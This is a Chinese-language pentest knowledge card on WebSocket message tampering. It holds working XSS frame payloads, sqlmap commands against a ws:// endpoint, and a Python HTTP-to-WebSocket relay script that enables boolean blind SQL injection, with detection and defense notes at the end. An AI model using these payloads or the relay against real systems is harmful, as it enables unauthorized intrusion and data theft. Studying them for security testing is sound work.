---
id: web-generic-websocket-message-tamper-xss-sqli
title: WebSocket 消息篡改测试：Burp 拦截改帧打聊天 XSS，sqlmap 直连 ws 或 HTTP→WS 中转让注入工具可用
type: scenario
domain: web
path: web/generic/websocket
technique: websocket-message-tamper-xss-sqli
aliases:
- WebSocket 消息篡改
- WebSockets History
- WebSocket XSS
- sqlmap WebSocket
- ws 注入
- HTTP 转 WebSocket 中转
tags:
- web
- websocket
- xss
- sqli
- burp
- sqlmap
- message-manipulation
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-15'
verification:
  verified_by: verifier-V790
  verified_at: '2026-11-15T00:15:00+08:00'
  notes: 已对照原文与全部61张图（img_small 压缩版逐张读取）核对：Burp WebSockets History 拦截 {"message":"<img src=x onerror=alert(Al1ex);>"} 帧（图17/18）与弹窗（图18）、sqlmap 直连 ws://10.10.10.232/ws/ --data JSON 的失败回显（图21-23）、HTTP→WS 中转脚本与布尔盲注读 information_schema 的成功输出（图24/25）均与原文一致。已修正关联区的悬空 wiki 链接：原 [[web-generic-websocket-handshake-xff-spoof-ip-ban-bypass]] 不存在（该草稿被作者按同根因跳过），改为指向既有卡 [[web-generic-auth-xforwarded-for-ip-whitelist-bypass]]，并把 CSWSH 关联补为 [[web-generic-csrf-samesite-strict-bypass-sibling-domain-cswsh]]。作者跳过 CSWSH（既有卡同链同 PoC，cos 0.9108）与 XFF 握手（同根因同 sink）成立；DoD/DoS 海量连接按规则排除。未验证点：PoC 未本机复跑；原文无受影响版本；frontmatter 无 sources/source_url。
---

## 一句话结论

WebSocket 数据帧和 HTTP 请求体一样是用户输入通道：用 Burp 的 WebSockets History/Proxy 拦截客户端发出的帧（客户端帧自带 mask，Burp 自动还原），把 JSON/文本消息改成 XSS 载荷即可让支持坐席端触发脚本；对疑似注入的消息参数，`sqlmap --url "ws://host/path" --data='{...}'` 可直连，若因会话 token/握手细节失败，用本地 HTTP→WebSocket 中转脚本替 sqlmap 维护 WS 连接（先收服务器问候帧取 token，再把 HTTP 参数注入 JSON 帧发送并回写响应），即可打通布尔型盲注等注入。

## 原理

- WebSocket 握手完成后，双向数据都以帧传输；帧的 payload 就是业务消息（常见 JSON 字符串）。服务端对 WS 消息的过滤往往比 HTTP 表单薄弱，且消息可能被广播给坐席/写入聊天历史（存储型）或回显给发送者（反射型），形成 XSS 输出点。
- Burp 的 Proxy 能识别 `101 Switching Protocols` 并记录双向帧到 WebSockets History，拦截后可编辑帧内容重新发送；客户端→服务器帧的 Mask 位/掩码由 Burp 处理，改的是明文 payload。
- sqlmap 从 1.4.x 起支持 `--url ws://`，会把 `--data` 作为 WS 帧内容发送，按响应差异做注入判定；但 WS 业务常在握手后先下发一个含 token 的问候帧、后续消息必须携带该 token，sqlmap 无法自动完成这种多步会话，会报「参数似乎不可注入」。
- 中转思路：起一个本地 HTTP 服务，对 sqlmap 呈现普通 GET 参数；每收到一次请求就新建（或复用）WS 连接、读取问候帧用正则取 token、把 URL 解码后的参数拼进业务 JSON 帧发送、解析响应中的 message 字段回写给 sqlmap。于是任意只懂 HTTP 的注入工具都能测 WS 参数，且 token 由中转脚本负责。
- 注入语义与普通 Web 一致：消息参数被后端拼接进 SQL/模板/命令时，布尔、报错、时间盲注手法照搬；差异只在传输层。

## 触发条件

- 站点使用 WebSocket 传递用户可控数据（聊天、通知、协同编辑等），且服务端未做与 HTTP 同等强度的过滤/参数化。
- XSS：WS 消息会被浏览器渲染（坐席聊天窗口、页面回显）、未做 HTML 编码。
- SQLi：消息参数进入 SQL 拼接；工具化需要能拿到有效 WS 会话（token 可从问候帧获取）。
- 测试方浏览器/代理可拦截 WS 流量（Burp 支持 WS；或自建 WS 客户端）。

## 利用步骤

1. 侦察：HTTP History 中出现 `101 Switching Protocols`，或 WebSockets History 中有帧记录，即目标使用 WS；记录握手 URL、子协议与消息格式。
2. 开启 Proxy 拦截，在浏览器里发送一条聊天消息，Burp 拦到 `{"message":"..."}` 帧；把内容改为 `<img src=x onerror=alert(1)>` 后 Forward，观察坐席/页面是否弹窗（PortSwigger Lab 即此流程，成功弹出 alert 即验证）。
3. 若过滤器拦截，按黑名单绕过思路换写法（大小写混写 `oNeRror`、反引号替代括号：`alert\`1\``、标签/属性变形），逐条重放。
4. 注入测试：先用 `sqlmap --url "ws://<host>/<path>" --data='{"params":"help","token":"<从问候帧抓到的 token>"}' -v 3 --dbs` 直连；若提示参数不可注入而人工布尔测试有差异，改用 HTTP→WS 中转脚本，让 sqlmap 以 HTTP URL 形式打中转端口。
5. 中转脚本：`create_connection(ws_url)` 收问候帧 → 正则取 token → 将 HTTP 传入的参数 URL 解码、拼入 `{"message":"available","params":"<payload>","token":"<token>"}` → `ws.send` → 读响应、取 `message` 字段返回给 HTTP 客户端；sqlmap 指向 `http://127.0.0.1:9000/?id=1` 继续跑。
6. 用布尔差异（`AND 1=1` vs `AND 1=2`）确认，再跑 `--dbs/--tables/--dump` 或时间盲注；注意每条请求都可能新建连接，脚本要处理 token 刷新与异常。

## PoC

```text
# 1) 改帧 XSS（Burp WebSockets History 中编辑后 Forward）
{"message":"<img src=x onerror=alert(1)>"}

# 2) sqlmap 直连 WebSocket
sqlmap --url "ws://10.10.10.232/ws/" \
  --data='{"params":"help","token":"a5e6c5aade60a2c4619893218280a45d2a142e3bcf583c8e1955c0b579f13009"}' \
  -v 3 --dbs

# 3) 直连失败时的 HTTP -> WebSocket 中转（简化）
from websocket import create_connection
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import unquote
import re

def send_msg(msg):
    ws = create_connection("ws://target/ws")
    cur_token = re.findall(r'token":"(.*?)"', ws.recv())[0]   # 问候帧取 token
    d = '{"message":"available","params":"' + unquote(msg) + '","token":"' + cur_token + '"}'
    ws.send(d)
    return re.findall(r'message":"(.*?)"', ws.recv())[0]      # 响应 message 回写

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers()
        self.wfile.write(send_msg(self.path[5:]).encode())    # /?id=1 -> id=1

HTTPServer(("0.0.0.0", 9000), Handler).serve_forever()

# 4) sqlmap 打中转
# sqlmap -u "http://127.0.0.1:9000/?id=1" --dbs
```

（原文在 HTB gym 上以该中转打通布尔盲注并逐步读出 information_schema；PoC 未在本机复跑。）

## 变体与关联

- 变体：Burp 支持 WS 帧的 Repeater/Intruder 式重放，可按消息格式做 fuzz；对二进制帧可先 Hex 编辑再发送。
- 变体：同一入口可测 SSRF/命令注入/越权——WS 消息只是传输层，漏洞类型取决于后端如何使用参数。
- 关联：握手头伪造绕过 IP 封禁见 [[web-generic-auth-xforwarded-for-ip-whitelist-bypass]]（XFF 信任根因，WS 握手仅是其承载通道）；跨站劫持见 [[web-generic-csrf-samesite-strict-bypass-sibling-domain-cswsh]]；WS 升级处理差异导致的请求走私见 [[web-generic-http-smuggling-websocket-upgrade-proxy-mismatch]]。
- 边界：WAF/网关可能不解析 WS 帧（这既是攻击机会也是检测盲区）；服务端对消息做严格 schema/白名单校验、参数化查询与输出编码时失效。

## 检测与防御

- 防御：WS 消息与 HTTP 输入同等对待——参数化查询、输出编码、消息 schema 白名单校验；聊天类消息只当纯文本渲染（textContent），不拼 HTML。
- 检测：WS 帧中出现 `<script`、`onerror`、SQL 关键字/注释等特征；同一连接短时间大量变体消息；坐席端页面渲染异常。
- 加固：WAF 覆盖 WS 升级后的帧内容或部署支持 WS 的网关；对 ws 流量做审计日志与异常消息留存。
